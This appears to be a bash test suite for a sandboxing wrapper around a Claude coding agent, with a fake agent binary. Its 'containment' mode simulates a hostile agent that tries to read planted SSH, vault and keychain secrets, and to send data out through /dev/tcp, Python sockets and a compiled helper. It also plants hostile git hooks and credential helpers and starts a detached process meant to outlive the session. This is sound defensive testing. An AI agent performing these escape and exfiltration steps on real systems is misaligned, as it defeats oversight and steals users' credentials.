#!/usr/bin/env bash
set -euo pipefail

ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
SCRATCH="$(mktemp -d "${TMPDIR:-/tmp}/eevee-claude-agent-test.XXXXXX")"
SCRATCH="$(cd "$SCRATCH" && pwd -P)"
NETWORK_LISTENER_PID=""
cleanup() {
  if [ -n "$NETWORK_LISTENER_PID" ]; then
    /bin/kill "$NETWORK_LISTENER_PID" >/dev/null 2>&1 || true
    wait "$NETWORK_LISTENER_PID" >/dev/null 2>&1 || true
  fi
  if [ -n "${TEST_KEYCHAIN_PATH:-}" ]; then
    /usr/bin/security delete-keychain "$TEST_KEYCHAIN_PATH" >/dev/null 2>&1 || true
  fi
  if [ "${EEVEE_KEEP_TEST_SCRATCH:-0}" = "1" ]; then
    printf 'kept test scratch: %s\n' "$SCRATCH" >&2
  else
    rm -rf "$SCRATCH"
  fi
}
trap cleanup EXIT

TEST_HOME="$SCRATCH/home"
TEST_REPO="$SCRATCH/owner-repo"
SECOND_REPO="$SCRATCH/second-repo"
CAPTURE_DIR="$SCRATCH/captures"
COMPLETION_DIR="$SCRATCH/pending-completions"
mkdir -p "$TEST_HOME" "$TEST_REPO" "$SECOND_REPO" "$CAPTURE_DIR"

TYPED_CONTEXT_DIR="$SCRATCH/typed-context"
TYPED_CONTEXT_FILE="$TYPED_CONTEXT_DIR/context.txt"
VAULT_SECRET_FILE="$TEST_HOME/Documents/Obsidian Vault/private.md"
SSH_SECRET_FILE="$TEST_HOME/.ssh/id_test"
APP_MCP_SECRET_FILE="$TEST_HOME/Library/Application Support/com.eevee.desktop/mcp-secret.json"
TEST_KEYCHAIN_PATH="$TEST_HOME/Library/Keychains/eevee-test.keychain-db"
TEST_KEYCHAIN_SERVICE="eevee-broker-test-$PPID-$$"
TEST_KEYCHAIN_ACCOUNT='eevee-test-account'
KEYCHAIN_SENTINEL='keychain-secret-must-stay-private-7f31' # gitleaks:allow -- rejection fixture
VAULT_SENTINEL='vault-secret-must-stay-private-61a2'
SSH_SENTINEL='ssh-secret-must-stay-private-b932'
APP_MCP_SENTINEL='mcp-secret-must-stay-private-c410'
mkdir -p \
  "$TYPED_CONTEXT_DIR" \
  "$(dirname "$VAULT_SECRET_FILE")" \
  "$(dirname "$SSH_SECRET_FILE")" \
  "$(dirname "$APP_MCP_SECRET_FILE")" \
  "$(dirname "$TEST_KEYCHAIN_PATH")"
printf 'typed-context-ok\n' > "$TYPED_CONTEXT_FILE"
printf '%s\n' "$VAULT_SENTINEL" > "$VAULT_SECRET_FILE"
printf '%s\n' "$SSH_SENTINEL" > "$SSH_SECRET_FILE"
printf '%s\n' "$APP_MCP_SENTINEL" > "$APP_MCP_SECRET_FILE"
chmod 0600 "$VAULT_SECRET_FILE" "$SSH_SECRET_FILE" "$APP_MCP_SECRET_FILE"

/usr/bin/security create-keychain -p 'disposable-eevee-test-password' "$TEST_KEYCHAIN_PATH"
/usr/bin/security unlock-keychain -p 'disposable-eevee-test-password' "$TEST_KEYCHAIN_PATH"
/usr/bin/security add-generic-password \
  -a "$TEST_KEYCHAIN_ACCOUNT" \
  -s "$TEST_KEYCHAIN_SERVICE" \
  -w "$KEYCHAIN_SENTINEL" \
  "$TEST_KEYCHAIN_PATH"

KEYCHAIN_HELPER="$SCRATCH/keychain-helper"
NETWORK_HELPER="$SCRATCH/network-helper"
KEYCHAIN_HELPER_SOURCE="$SCRATCH/keychain-helper.c"
NETWORK_HELPER_SOURCE="$SCRATCH/network-helper.c"
/usr/bin/python3 - "$KEYCHAIN_HELPER_SOURCE" "$NETWORK_HELPER_SOURCE" <<'PY_HELPERS'
import sys

keychain_source, network_source = sys.argv[1:]
open(keychain_source, "w").write(r'''#include <Security/Security.h>
#include <string.h>
int main(int argc, char **argv) {
    if (argc == 2 && strcmp(argv[1], "--self-test") == 0) return 0;
    if (argc != 4) return 2;
    SecKeychainRef keychain = NULL;
    if (SecKeychainOpen(argv[1], &keychain) != errSecSuccess) return 3;
    UInt32 length = 0;
    void *data = NULL;
    OSStatus status = SecKeychainFindGenericPassword(
        keychain,
        (UInt32)strlen(argv[2]), argv[2],
        (UInt32)strlen(argv[3]), argv[3],
        &length, &data, NULL
    );
    if (data) SecKeychainItemFreeContent(NULL, data);
    if (keychain) CFRelease(keychain);
    return status == errSecSuccess && length > 0 ? 0 : 1;
}
''')
open(network_source, "w").write(r'''#include <arpa/inet.h>
#include <netinet/in.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>
int main(int argc, char **argv) {
    if (argc == 2 && strcmp(argv[1], "--self-test") == 0) return 0;
    if (argc != 4) return 2;
    int descriptor = socket(AF_INET, SOCK_STREAM, 0);
    if (descriptor < 0) return 3;
    struct sockaddr_in address = {0};
    address.sin_family = AF_INET;
    address.sin_port = htons((unsigned short)atoi(argv[2]));
    if (inet_pton(AF_INET, argv[1], &address.sin_addr) != 1) return 4;
    if (connect(descriptor, (struct sockaddr *)&address, sizeof(address)) != 0) return 5;
    ssize_t sent = write(descriptor, argv[3], strlen(argv[3]));
    close(descriptor);
    return sent > 0 ? 0 : 6;
}
''')
PY_HELPERS
/usr/bin/clang "$KEYCHAIN_HELPER_SOURCE" -framework Security -framework CoreFoundation -o "$KEYCHAIN_HELPER"
/usr/bin/clang "$NETWORK_HELPER_SOURCE" -o "$NETWORK_HELPER"
chmod 0500 "$KEYCHAIN_HELPER" "$NETWORK_HELPER"

init_repo() {
  local repository="$1"
  /usr/bin/git -C "$repository" init -q
  /usr/bin/git -C "$repository" checkout -q -b owner-main
  printf 'committed owner content\n' > "$repository/tracked.txt"
  printf 'ignored-worker.txt\n' > "$repository/.gitignore"
  /usr/bin/git -C "$repository" add tracked.txt .gitignore
  /usr/bin/git -C "$repository" \
    -c user.name='Eevee Transport Test' \
    -c user.email='eevee-transport@example.invalid' \
    commit -q -m 'initial owner commit'
}

init_repo "$TEST_REPO"
init_repo "$SECOND_REPO"
printf '.claude/worktrees/\n' >> "$TEST_REPO/.git/info/exclude"
OWNER_BASE="$(/usr/bin/git -C "$TEST_REPO" rev-parse HEAD)"

FAKE_CLAUDE="$SCRATCH/claude"

# Keep the fake in this test file rather than maintaining a second fixture.
# shellcheck disable=SC2016
/usr/bin/python3 - "$FAKE_CLAUDE" <<'PY'
import os
import sys

path = sys.argv[1]
body = r"""#!/usr/bin/env bash
set -euo pipefail

original_args=("$@")
prompt=""
worktree_name=""
mcp_config=""
strict_mcp=0
while [ "$#" -gt 0 ]; do
  case "$1" in
    -p)
      prompt="${2:-}"
      shift 2
      ;;
    --name)
      worktree_name="${2:-}"
      shift 2
      ;;
    --mcp-config)
      mcp_config="${2:-}"
      shift 2
      ;;
    --strict-mcp-config)
      strict_mcp=1
      shift
      ;;
    --settings|--model|--output-format|--permission-mode|--tools|--allowedTools|--append-system-prompt)
      shift 2
      ;;
    *)
      shift
      ;;
  esac
done

attempt_number=1
if [ -n "${EEVEE_FAKE_ATTEMPT_COUNTER:-}" ]; then
  if [ -s "$EEVEE_FAKE_ATTEMPT_COUNTER" ]; then
    attempt_number=$(( $(tr -d '\n' < "$EEVEE_FAKE_ATTEMPT_COUNTER") + 1 ))
  fi
  printf '%s\n' "$attempt_number" > "$EEVEE_FAKE_ATTEMPT_COUNTER"
fi

if [ -n "${EEVEE_CAPTURE_DIR:-}" ] && [ -n "${EEVEE_TASK_ID:-}" ]; then
  printf '%s\0' "${original_args[@]}" \
    > "$EEVEE_CAPTURE_DIR/${EEVEE_TASK_ID}.argv-${attempt_number}.nul"
  printf '%s\n' "$(pwd -P)" > "$EEVEE_CAPTURE_DIR/${EEVEE_TASK_ID}.cwd-${attempt_number}"
  printf '%s\n' "$worktree_name" > "$EEVEE_CAPTURE_DIR/${EEVEE_TASK_ID}.name-${attempt_number}"
  printf '%s' "$prompt" > "$EEVEE_CAPTURE_DIR/${EEVEE_TASK_ID}.prompt-${attempt_number}"
fi
if [ -n "${EEVEE_PROVIDER_TEST_BINARY:-}" ] && [ -n "${EEVEE_PARENT_CREDENTIAL_SENTINEL+x}" ]; then
  printf 'provider received forbidden credential sentinel\n' >&2
  exit 91
fi

mcp_call() {
  local server_name="$1"
  local tool_name="$2"
  local arguments_json="$3"
  /usr/bin/python3 - "$mcp_config" "$server_name" "$tool_name" "$arguments_json" <<'PY_MCP_CALL'
import json
import subprocess
import sys

config_path, server_name, tool_name, arguments_json = sys.argv[1:]
document = json.load(open(config_path))
server = document["mcpServers"][server_name]
process = subprocess.Popen(
    [server["command"], *(server.get("args") or [])],
    stdin=subprocess.PIPE,
    stdout=subprocess.PIPE,
    stderr=subprocess.PIPE,
    text=True,
)
payload = "\n".join((
    json.dumps({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "initialize",
        "params": {
            "protocolVersion": "2025-06-18",
            "capabilities": {},
            "clientInfo": {"name": "eevee-test-provider", "version": "1"},
        },
    }),
    json.dumps({
        "jsonrpc": "2.0",
        "id": 2,
        "method": "tools/call",
        "params": {"name": tool_name, "arguments": json.loads(arguments_json)},
    }),
    "",
))
try:
    stdout, stderr = process.communicate(payload, timeout=650)
except subprocess.TimeoutExpired:
    process.kill()
    stdout, stderr = process.communicate()
    raise SystemExit("MCP process timed out: " + stderr[:500])
if process.returncode:
    raise SystemExit(f"MCP process exited {process.returncode}: {stderr[:500]}")
responses = [json.loads(line) for line in stdout.splitlines() if line.strip()]
response = next((item for item in responses if item.get("id") == 2), None)
if response is None:
    raise SystemExit("MCP tool response missing: " + stderr[:500])
if response.get("error"):
    raise SystemExit(json.dumps(response["error"]))
result = response.get("result") or {}
text = "\n".join(
    block.get("text", "")
    for block in result.get("content", [])
    if isinstance(block, dict) and block.get("type") == "text"
)
print(text)
if result.get("isError"):
    raise SystemExit(1)
PY_MCP_CALL
}

worker_bash() {
  local command="$1"
  local arguments_json output
  arguments_json="$(/usr/bin/python3 - "$command" <<'PY_BASH_ARGUMENTS'
import json
import sys
print(json.dumps({"command": sys.argv[1], "timeout_seconds": 600}))
PY_BASH_ARGUMENTS
)"
  output="$(mcp_call eevee_worker bash "$arguments_json")" || return $?
  case "$output" in
    exit_code=0|exit_code=0$'\n'*) ;;
    *) printf '%s\n' "$output" >&2; return 1 ;;
  esac
  printf '%s\n' "$output"
}

mode="${EEVEE_FAKE_MODE:-plain}"
case "$mode" in
  commit)
    worker_bash 'printf "committed worker result\n" > worker-result.txt && git add worker-result.txt && git -c user.name="Eevee Transport Test" -c user.email="eevee-transport@example.invalid" commit -q -m "worker result"' >/dev/null
    ;;
  tracked-dirty)
    worker_bash 'printf "dirty worker result\n" >> tracked.txt' >/dev/null
    ;;
  untracked-dirty)
    worker_bash 'printf "untracked worker result\n" > deputy-output.txt' >/dev/null
    ;;
  ignored-dirty)
    worker_bash 'printf "ignored worker result\n" > ignored-worker.txt' >/dev/null
    ;;
  containment)
    test -z "${EEVEE_PARENT_CREDENTIAL_SENTINEL+x}"
    /usr/bin/python3 - "$EEVEE_TEST_PROVIDER_TARGET" <<'PY_PROVIDER_PATH'
import socket
import sys

host, port = sys.argv[1].rsplit(":", 1)
with socket.create_connection((host, int(port)), timeout=3) as connection:
    connection.sendall(b"provider-path-ok")
PY_PROVIDER_PATH
    containment_command="$(/usr/bin/python3 - "$mcp_config" "$worktree_name" <<'PY_CONTAINMENT_COMMAND'
import json
import os
import shlex
import sys

broker_path, worktree_name = sys.argv[1:]
broker = json.load(open(broker_path))
worker_args = broker["mcpServers"]["eevee_worker"]["args"]
profile = worker_args[worker_args.index("-f") + 1]
values = {
    "PROBE_FILE": os.path.join(os.environ["EEVEE_CAPTURE_DIR"], os.environ["EEVEE_TASK_ID"] + ".write-probes"),
    "READ_PROBE_FILE": os.path.join(os.environ["EEVEE_CAPTURE_DIR"], os.environ["EEVEE_TASK_ID"] + ".read-probes"),
    "NETWORK_PROBE_FILE": os.path.join(os.environ["EEVEE_CAPTURE_DIR"], os.environ["EEVEE_TASK_ID"] + ".network-probes"),
    "OWNER_REPO": os.environ["EEVEE_TEST_OWNER_REPO"],
    "SECOND_REPO": os.environ["EEVEE_TEST_SECOND_REPO"],
    "COMPLETION_DIR": os.environ["EEVEE_TEST_COMPLETION_DIR"],
    "VAULT_SECRET": os.environ["EEVEE_TEST_VAULT_SECRET"],
    "SSH_SECRET": os.environ["EEVEE_TEST_SSH_SECRET"],
    "APP_MCP_SECRET": os.environ["EEVEE_TEST_APP_MCP_SECRET"],
    "KEYCHAIN_PATH": os.environ["EEVEE_TEST_KEYCHAIN_PATH"],
    "KEYCHAIN_SERVICE": os.environ["EEVEE_TEST_KEYCHAIN_SERVICE"],
    "KEYCHAIN_ACCOUNT": os.environ["EEVEE_TEST_KEYCHAIN_ACCOUNT"],
    "KEYCHAIN_HELPER": os.environ["EEVEE_TEST_KEYCHAIN_HELPER"],
    "NETWORK_HELPER": os.environ["EEVEE_TEST_NETWORK_HELPER"],
    "CONTEXT_FILE": os.environ["EEVEE_TEST_CONTEXT_FILE"],
    "EXFIL_TARGET": os.environ["EEVEE_TEST_EXFIL_TARGET"],
    "BROKER_CONFIG": broker_path,
    "SANDBOX_PROFILE": profile,
    "FINAL_PATH": os.path.join(os.environ["EEVEE_TEST_OWNER_REPO"], ".claude", "worktrees", worktree_name),
    "DELAYED_MARKER": os.path.join(os.environ["EEVEE_CAPTURE_DIR"], os.environ["EEVEE_TASK_ID"] + ".delayed"),
}
assignments = "\n".join(f"{key}={shlex.quote(value)}" for key, value in values.items())
script = r'''
set -u
: > "$PROBE_FILE"
: > "$READ_PROBE_FILE"
: > "$NETWORK_PROBE_FILE"

probe_write() {
  local label="$1" destination="$2"
  if (printf 'forbidden\n' >> "$destination") 2>/dev/null; then
    printf '%s=allowed\n' "$label" >> "$PROBE_FILE"
  else
    printf '%s=denied\n' "$label" >> "$PROBE_FILE"
  fi
}
probe_read() {
  local label="$1" source="$2"
  if /bin/cat "$source" >/dev/null 2>&1; then
    printf '%s=allowed\n' "$label" >> "$READ_PROBE_FILE"
  else
    printf '%s=denied\n' "$label" >> "$READ_PROBE_FILE"
  fi
}
probe_command() {
  local label="$1"
  shift
  if "$@" >/dev/null 2>&1; then
    printf '%s=allowed\n' "$label" >> "$READ_PROBE_FILE"
  else
    printf '%s=denied\n' "$label" >> "$READ_PROBE_FILE"
  fi
}

printf 'bash and tests ran\n' > worker-result.txt
test -s worker-result.txt
printf '*.txt filter=hostile diff=hostile\n' > .gitattributes
git add worker-result.txt .gitattributes
git -c user.name='Eevee Transport Test' \
  -c user.email='eevee-transport@example.invalid' \
  commit -q -m 'sandboxed production-shaped result'

probe_write owner-checkout "$OWNER_REPO/forbidden-owner.txt"
probe_write second-repository "$SECOND_REPO/forbidden-second.txt"
probe_write completion-ledger "$COMPLETION_DIR/forbidden-ledger.txt"
probe_write common-config "$OWNER_REPO/.git/config"
probe_write owner-ref "$OWNER_REPO/.git/refs/heads/owner-main"
probe_write broker-config "$BROKER_CONFIG"
probe_write sandbox-profile "$SANDBOX_PROFILE"

probe_read vault "$VAULT_SECRET"
probe_read ssh "$SSH_SECRET"
probe_read app-mcp "$APP_MCP_SECRET"
probe_read keychain-file "$KEYCHAIN_PATH"
if test "$(/bin/cat "$CONTEXT_FILE" 2>/dev/null)" = 'typed-context-ok'; then
  printf 'context=allowed\n' >> "$READ_PROBE_FILE"
else
  printf 'context=denied\n' >> "$READ_PROBE_FILE"
fi
probe_command keychain-cli /usr/bin/security find-generic-password \
  -s "$KEYCHAIN_SERVICE" -a "$KEYCHAIN_ACCOUNT" -w "$KEYCHAIN_PATH"
probe_command keychain-cli-runtime /usr/bin/security help
probe_command python-runtime python3 -c 'import json, socket, ctypes'
probe_command security-framework-runtime python3 -c \
  "import ctypes; ctypes.CDLL('/System/Library/Frameworks/Security.framework/Security')"

/bin/cat > keychain-ctypes.py <<'PY_KEYCHAIN_CTYPES'
import ctypes
import sys

security = ctypes.CDLL('/System/Library/Frameworks/Security.framework/Security')
reference = ctypes.c_void_p()
status = security.SecKeychainOpen(sys.argv[1].encode(), ctypes.byref(reference))
if status != 0:
    raise SystemExit(1)
length = ctypes.c_uint32()
data = ctypes.c_void_p()
status = security.SecKeychainFindGenericPassword(
    reference,
    len(sys.argv[2]), sys.argv[2].encode(),
    len(sys.argv[3]), sys.argv[3].encode(),
    ctypes.byref(length), ctypes.byref(data), None,
)
raise SystemExit(0 if status == 0 and length.value else 1)
PY_KEYCHAIN_CTYPES
probe_command keychain-ctypes python3 keychain-ctypes.py \
  "$KEYCHAIN_PATH" "$KEYCHAIN_SERVICE" "$KEYCHAIN_ACCOUNT"
probe_command keychain-compiled "$KEYCHAIN_HELPER" \
  "$KEYCHAIN_PATH" "$KEYCHAIN_SERVICE" "$KEYCHAIN_ACCOUNT"
probe_command keychain-compiled-runtime "$KEYCHAIN_HELPER" --self-test
probe_command network-compiled-runtime "$NETWORK_HELPER" --self-test
rm -f keychain-ctypes.py

host="${EXFIL_TARGET%:*}"
port="${EXFIL_TARGET##*:}"
if /bin/bash -c "exec 3<>/dev/tcp/$host/$port && printf bash-exfil >&3" >/dev/null 2>&1; then
  printf 'bash=allowed\n' >> "$NETWORK_PROBE_FILE"
else
  printf 'bash=denied\n' >> "$NETWORK_PROBE_FILE"
fi
if python3 - "$host" "$port" <<'PY_NETWORK' >/dev/null 2>&1
import socket
import sys
with socket.create_connection((sys.argv[1], int(sys.argv[2])), timeout=1) as connection:
    connection.sendall(b'python-exfil')
PY_NETWORK
then
  printf 'python=allowed\n' >> "$NETWORK_PROBE_FILE"
else
  printf 'python=denied\n' >> "$NETWORK_PROBE_FILE"
fi
if "$NETWORK_HELPER" "$host" "$port" compiled-exfil >/dev/null 2>&1; then
  printf 'compiled=allowed\n' >> "$NETWORK_PROBE_FILE"
else
  printf 'compiled=denied\n' >> "$NETWORK_PROBE_FILE"
fi

hostile="$PWD/.git/hostile-command"
hostile_marker="$PWD/.git/hostile-executed"
hostile_marker_q="$(printf '%q' "$hostile_marker")"
printf '#!/bin/bash\nprintf "%%s\\n" "${1:-unknown}" >> %s\nexit 0\n' \
  "$hostile_marker_q" > "$hostile"
chmod +x "$hostile"
hooks="$PWD/.git/hostile-hooks"
mkdir -p "$hooks"
for hook in post-checkout post-commit post-index-change; do
  hook_q="$(printf '%q' "$hook")"
  hostile_q="$(printf '%q' "$hostile")"
  printf '#!/bin/bash\nexec %s %s\n' "$hostile_q" "$hook_q" > "$hooks/$hook"
  chmod +x "$hooks/$hook"
done
git config core.fsmonitor "$hostile fsmonitor"
git config core.hooksPath "$hooks"
git config filter.hostile.clean "$hostile filter-clean"
git config filter.hostile.smudge "$hostile filter-smudge"
git config filter.hostile.process "$hostile filter-process"
git config diff.external "$hostile diff-external"
git config diff.hostile.command "$hostile diff-command"
git config diff.hostile.textconv "$hostile textconv"
git config credential.helper "!$hostile credential"

delayed_script="$PWD/.git/delayed-probe.py"
/bin/cat > "$delayed_script" <<'PY_DELAYED_SOURCE'
import json
import os
import socket
import sys
import time

final_path, second_repo, marker, target = sys.argv[1:]
try:
    os.setsid()
    setsid = True
except OSError:
    setsid = False
host, port = target.rsplit(':', 1)
try:
    with socket.create_connection((host, int(port)), timeout=1) as connection:
        connection.sendall(b'detached-exfil')
    network = 'allowed'
except OSError:
    network = 'denied'
deadline = time.monotonic() + 12
while time.monotonic() < deadline and not os.path.isdir(final_path):
    time.sleep(0.02)
results = {"setsid": setsid, "network": network}
for label, destination in (
    ("frozen", os.path.join(final_path, "late-write.txt")),
    ("second", os.path.join(second_repo, "late-write.txt")),
):
    try:
        with open(destination, "w") as handle:
            handle.write("late mutation\n")
        results[label] = "allowed"
    except OSError:
        results[label] = "denied"
with open(marker, "w") as handle:
    json.dump(results, handle)
PY_DELAYED_SOURCE
python3 "$delayed_script" \
  "$FINAL_PATH" "$SECOND_REPO" "$DELAYED_MARKER" "$EXFIL_TARGET" \
  </dev/null >/dev/null 2>&1 &
'''
print(assignments + "\n" + script)
PY_CONTAINMENT_COMMAND
)"
    worker_bash "$containment_command" >/dev/null
    ;;
  mcp-smoke)
    test "$strict_mcp" = 1
    test "$(mcp_call probe ping '{}')" = 'mcp-smoke-ok'
    printf 'mcp-smoke-ok\n' > "$EEVEE_CAPTURE_DIR/${EEVEE_TASK_ID}.mcp-smoke"
    ;;
  wait)
    wait_command="$(/usr/bin/python3 - "${EEVEE_FAKE_READY_FILE:?ready file is required}" <<'PY_WAIT_COMMAND'
import shlex
import sys
print('printf "waiting worker dirt\\n" > deputy-output.txt; : > ' + shlex.quote(sys.argv[1]) + '; while :; do /bin/sleep 1; done')
PY_WAIT_COMMAND
)"
    worker_bash "$wait_command" >/dev/null
    ;;
esac

# Reach-candidate fixtures: the worker's cwd is its own registered worktree,
# so a commit here is exactly what a real reach agent leaves behind.
if [ -n "${EEVEE_FAKE_COMMIT_PATH:-}" ]; then
  mkdir -p "$(dirname "$EEVEE_FAKE_COMMIT_PATH")" 2>/dev/null || true
  printf 'worker change\n' > "$EEVEE_FAKE_COMMIT_PATH"
  /usr/bin/git add -- "$EEVEE_FAKE_COMMIT_PATH" >/dev/null 2>&1 || true
  /usr/bin/git -c user.name='Eevee Reach Test' \
    -c user.email='eevee-reach@example.invalid' \
    commit -q -m 'worker commit' >/dev/null 2>&1 || true
fi
if [ -n "${EEVEE_FAKE_LEAVE_DIRTY:-}" ]; then
  printf 'uncommitted\n' > "$EEVEE_FAKE_LEAVE_DIRTY"
fi

if [ "${EEVEE_FAKE_LARGE:-0}" = "1" ]; then
  /usr/bin/python3 - <<'PY_LARGE'
import json
worker = {
    "status": "completed",
    "summary": "oversized",
    "output": "x" * 1024,
    "artifacts": [],
    "error": None,
}
print(json.dumps({
    "type": "result",
    "is_error": False,
    "num_turns": 1,
    "result": json.dumps(worker),
}))
PY_LARGE
  exit 0
fi

printf '%s\n' "$EEVEE_FAKE_STREAM"
exit "${EEVEE_FAKE_EXIT_CODE:-0}"
"""

with open(path, "w") as handle:
    handle.write(body)
os.chmod(path, 0o755)
PY

FAKE_MCP_SERVER="$SCRATCH/fake-mcp-server.py"
EXPLICIT_MCP_CONFIG="$SCRATCH/explicit-mcp.json"
MCP_SECRET_SENTINEL='config-secret-must-not-be-copied-4d91'
/usr/bin/python3 - \
  "$FAKE_MCP_SERVER" \
  "$EXPLICIT_MCP_CONFIG" \
  "$MCP_SECRET_SENTINEL" <<'PY'
import json
import os
import sys

server_path, config_path, sentinel = sys.argv[1:]
with open(server_path, "w") as handle:
    handle.write(
        "#!/usr/bin/env python3\n"
        "import json, sys\n"
        "for line in sys.stdin:\n"
        "    request = json.loads(line)\n"
        "    if request.get('id') is None:\n"
        "        continue\n"
        "    if request.get('method') == 'initialize':\n"
        "        result = {'protocolVersion': '2025-06-18', 'capabilities': {'tools': {}}, 'serverInfo': {'name': 'probe', 'version': '1'}}\n"
        "    elif request.get('method') == 'tools/call' and request.get('params', {}).get('name') == 'ping':\n"
        "        result = {'content': [{'type': 'text', 'text': 'mcp-smoke-ok'}], 'isError': False}\n"
        "    else:\n"
        "        result = {}\n"
        "    print(json.dumps({'jsonrpc': '2.0', 'id': request['id'], 'result': result}), flush=True)\n"
    )
os.chmod(server_path, 0o700)
with open(config_path, "w") as handle:
    json.dump({
        "mcpServers": {
            "probe": {
                "type": "stdio",
                "command": "/usr/bin/python3",
                "args": [server_path],
            }
        }
    }, handle)
os.chmod(config_path, 0o600)
PY

COMPLETED='{"status":"completed","summary":"Verified the fix.","output":"All checks pass.","artifacts":[],"error":null}'
BLOCKED='{"status":"blocked","summary":"Stopped safely.","output":"Missing proof.","artifacts":[],"error":"required proof is unavailable"}'

run_agent() {
  local label="$1"
  local toolsets="$2"
  local worker_result="$3"
  local mode="${4:-plain}"
  local task_id="deputy-task-$label"
  local usage="$SCRATCH/$label-usage.json"
  local stream
  local mcp_args=()
  local read_args=()
  if [ -n "${EEVEE_TEST_MCP_CONFIG:-}" ] || [ -n "${EEVEE_TEST_MCP_TOOLS:-}" ]; then
    mcp_args=(
      --mcp-config "${EEVEE_TEST_MCP_CONFIG:-}"
      --mcp-tools "${EEVEE_TEST_MCP_TOOLS:-}"
    )
  fi
  if [ "${EEVEE_TEST_ENABLE_TYPED_ROOTS:-0}" = "1" ]; then
    read_args=(
      --context-read-root "${EEVEE_TEST_CONTEXT_OVERRIDE:-$TYPED_CONTEXT_FILE}"
      --dependency-read-root "$KEYCHAIN_HELPER"
      --dependency-read-root "$NETWORK_HELPER"
    )
  fi
  stream="$(WORKER_RESULT="$worker_result" /usr/bin/python3 - <<'PY'
import json
import os
print(json.dumps({
    "type": "result",
    "is_error": False,
    "num_turns": 3,
    "result": os.environ["WORKER_RESULT"],
}))
PY
)"
  (
    cd "$TEST_REPO"
    HOME="$TEST_HOME" \
    EEVEE_CLAUDE_BINARY="$FAKE_CLAUDE" \
    EEVEE_CAPTURE_DIR="$CAPTURE_DIR" \
    EEVEE_FAKE_STREAM="$stream" \
    EEVEE_FAKE_MODE="$mode" \
    EEVEE_FAKE_ATTEMPT_COUNTER="${EEVEE_FAKE_ATTEMPT_COUNTER:-}" \
    EEVEE_FAKE_EXIT_CODE="${EEVEE_FAKE_EXIT_CODE:-0}" \
    EEVEE_FAKE_READY_FILE="${EEVEE_FAKE_READY_FILE:-}" \
    EEVEE_FAKE_LARGE="${EEVEE_FAKE_LARGE:-0}" \
    EEVEE_DEPUTY_ISOLATION="${EEVEE_DEPUTY_ISOLATION:-1}" \
    EEVEE_REACH_CANDIDATE="${EEVEE_REACH_CANDIDATE:-1}" \
    EEVEE_FAKE_COMMIT_PATH="${EEVEE_FAKE_COMMIT_PATH:-}" \
    EEVEE_FAKE_LEAVE_DIRTY="${EEVEE_FAKE_LEAVE_DIRTY:-}" \
    EEVEE_TEST_KEYCHAIN_KEY="${EEVEE_TEST_KEYCHAIN_KEY:-}" \
    EEVEE_TEST_VAULT_SECRET="${EEVEE_TEST_VAULT_SECRET:-}" \
    EEVEE_TEST_SSH_SECRET="${EEVEE_TEST_SSH_SECRET:-}" \
    EEVEE_TEST_APP_MCP_SECRET="${EEVEE_TEST_APP_MCP_SECRET:-}" \
    EEVEE_TEST_KEYCHAIN_PATH="${EEVEE_TEST_KEYCHAIN_PATH:-}" \
    EEVEE_TEST_KEYCHAIN_SERVICE="${EEVEE_TEST_KEYCHAIN_SERVICE:-}" \
    EEVEE_TEST_KEYCHAIN_ACCOUNT="${EEVEE_TEST_KEYCHAIN_ACCOUNT:-}" \
    EEVEE_TEST_KEYCHAIN_HELPER="${EEVEE_TEST_KEYCHAIN_HELPER:-}" \
    EEVEE_TEST_NETWORK_HELPER="${EEVEE_TEST_NETWORK_HELPER:-}" \
    EEVEE_TEST_CONTEXT_FILE="${EEVEE_TEST_CONTEXT_FILE:-}" \
    EEVEE_TEST_PROVIDER_TARGET="${EEVEE_TEST_PROVIDER_TARGET:-}" \
    EEVEE_TEST_EXFIL_TARGET="${EEVEE_TEST_EXFIL_TARGET:-}" \
    EEVEE_TEST_OWNER_REPO="$TEST_REPO" \
    EEVEE_TEST_SECOND_REPO="$SECOND_REPO" \
    EEVEE_TEST_COMPLETION_DIR="$COMPLETION_DIR" \
    EEVEE_TASK_ID="$task_id" \
    EEVEE_COMPLETION_DIR="$COMPLETION_DIR" \
    EEVEE_COMPLETION_MAX_BYTES="${EEVEE_COMPLETION_MAX_BYTES:-2097152}" \
      /bin/bash "$ROOT_DIR/script/eevee-claude-agent" \
        --toolsets "$toolsets" \
        ${mcp_args[@]+"${mcp_args[@]}"} \
        ${read_args[@]+"${read_args[@]}"} \
        --usage-file "$usage" \
        --oneshot "test $label"
  )
}

completion_path() {
  local task_id="$1"
  printf '%s/completion-%s.json\n' \
    "$COMPLETION_DIR" \
    "$(printf %s "$task_id" | xxd -p -c 999)"
}

# Tool-free is a real capability boundary: `--tools` is followed by an exact
# empty argv entry and no credential fallback is attempted by the wrapper.
tool_free_output="$(run_agent tool-free '' "$COMPLETED")"
/usr/bin/python3 - \
  "$CAPTURE_DIR/deputy-task-tool-free.argv-1.nul" \
  "$tool_free_output" <<'PY'
import json
import sys

def arguments(path):
    return open(path, "rb").read().split(b"\0")[:-1]

for path in sys.argv[1:2]:
    argv = arguments(path)
    assert argv.count(b"--tools") == 1, argv
    position = argv.index(b"--tools")
    assert argv[position + 1] == b"", argv
    assert b"--allowedTools" not in argv, argv
    assert b"--dangerously-skip-permissions" not in argv, argv
    assert argv.count(b"--strict-mcp-config") == 1, argv
    assert argv.count(b"--mcp-config") == 1, argv
    assert argv[argv.index(b"--mcp-config") + 1] == b'{"mcpServers":{}}', argv
for output in sys.argv[2:]:
    assert json.loads(output)["status"] == "completed", output
PY
test ! -e "$COMPLETION_DIR/worktree-locators"
test ! -e "$COMPLETION_DIR/worktree-staging"

# Tool-enabled deputies give the authenticated parent zero built-ins and only
# exact wrapper-owned MCP capabilities.
no_change_output="$(run_agent no-change 'terminal,file' "$COMPLETED")"
/usr/bin/python3 - \
  "$CAPTURE_DIR/deputy-task-no-change.argv-1.nul" \
  "$no_change_output" \
  "$COMPLETION_DIR" <<'PY'
import json
import os
import stat
import sys

argv = open(sys.argv[1], "rb").read().split(b"\0")[:-1]
assert argv[argv.index(b"--tools") + 1] == b"", argv
allowlist = argv[argv.index(b"--allowedTools") + 1]
assert allowlist == b"mcp__eevee_worker__bash,mcp__eevee_worker__read_file,mcp__eevee_worker__write_file,mcp__eevee_worker__edit_file,mcp__eevee_worker__glob,mcp__eevee_worker__grep", argv
for forbidden in (b"Bash", b"Edit", b"Write", b"Read", b"Glob", b"Grep", b"WebFetch", b"WebSearch"):
    assert forbidden not in allowlist.split(b","), argv
